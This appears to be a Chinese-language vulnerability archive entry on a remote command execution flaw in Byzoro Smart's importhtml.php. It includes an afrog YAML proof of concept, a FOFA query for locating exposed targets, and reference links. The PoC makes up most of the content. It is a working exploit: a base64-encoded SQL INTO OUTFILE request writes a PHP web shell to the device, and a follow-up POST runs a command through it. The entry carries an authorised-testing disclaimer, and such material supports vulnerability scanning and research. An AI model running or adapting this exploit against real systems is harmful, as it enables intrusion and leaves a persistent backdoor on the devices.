---
title: 'byzoro-smart-importhtml-rce: 百卓 Smart importhtml.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Byzoro Smart
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/byzoro-smart-importhtml-rce.yaml
biupoc_url: https://poc.biu.life/ti/Hn4IU1SZW_p19b9VNCLNxHDQqqPNskeCXdFXikQxXsWMuUudTHRvMUpzTZIr0jENlzQP7n7GIJvtRyufyJjPhH36mZRNR2fPWAbauYoP9wNCQYzFJ4USH7JEBCfomnCoDJE
references:
- https://peiqi.wgpsec.org/wiki/iot/%E7%99%BE%E5%8D%93/%E7%99%BE%E5%8D%93%20Smart%20importhtml.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/m0_64366018/article/details/135602512
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%99%BE%E5%8D%93Smart%20S85F%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/2025613.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://nvd.nist.gov/vuln/detail/CVE-2023-4120
- https://github.com/emadshanab/goby-poc6/blob/master/Byzoro-smart-importhtml.php-RCE-(CNVD-2021-40201).json
- https://cve.imfht.com/detail/CVE-2023-4120?lang=en
- https://www.saury.net/1587.html
- https://github.com/Threekiii/Awesome-POC
---

# byzoro-smart-importhtml-rce: 百卓 Smart importhtml.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Hn4IU1SZW_p19b9VNCLNxHDQqqPNskeCXdFXikQxXsWMuUudTHRvMUpzTZIr0jENlzQP7n7GIJvtRyufyJjPhH36mZRNR2fPWAbauYoP9wNCQYzFJ4USH7JEBCfomnCoDJE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Byzoro Smart
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

百卓 importhtml.php文件sql语句无过滤，通过Sql语句可远程命令执行fofa: title="Smart管理平台"

## PoC

```yaml
id: byzoro-smart-importhtml-rce

info:
  name: 百卓 Smart importhtml.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    百卓 importhtml.php文件sql语句无过滤，通过Sql语句可远程命令执行
    fofa: title="Smart管理平台"
  tags: byzoro,smart,importhtml,rce
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /importhtml.php?type=exporthtmlmail&tab=tb_RCtrlLog&sql=c2VsZWN0IDB4M2MzZjcwNjg3MDIwNjU2MzY4NmYyMDczNzk3Mzc0NjU2ZDI4MjQ1ZjUwNGY1MzU0NWIyMjYzNmQ2NDIyNWQyOTNiM2YzZSBpbnRvIG91dGZpbGUgJy91c3IvaGRkb2NzL25zZy9hcHAvc3lzMS5waHAn
    expression: response.status == 200
  r1:
    request:
      method: POST
      path: /app/sys1.php
      body: |
        cmd=id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_byzoro-smart-importhtml-rce-百卓-smart-importhtml-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_byzoro-smart-importhtml-rce-百卓-smart-importhtml-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/byzoro-smart-importhtml-rce.yaml
- https://peiqi.wgpsec.org/wiki/iot/%E7%99%BE%E5%8D%93/%E7%99%BE%E5%8D%93%20Smart%20importhtml.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/m0_64366018/article/details/135602512
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%99%BE%E5%8D%93Smart%20S85F%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/2025613.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://nvd.nist.gov/vuln/detail/CVE-2023-4120
- https://github.com/emadshanab/goby-poc6/blob/master/Byzoro-smart-importhtml.php-RCE-(CNVD-2021-40201).json
- https://cve.imfht.com/detail/CVE-2023-4120?lang=en
- https://www.saury.net/1587.html
- https://github.com/Threekiii/Awesome-POC
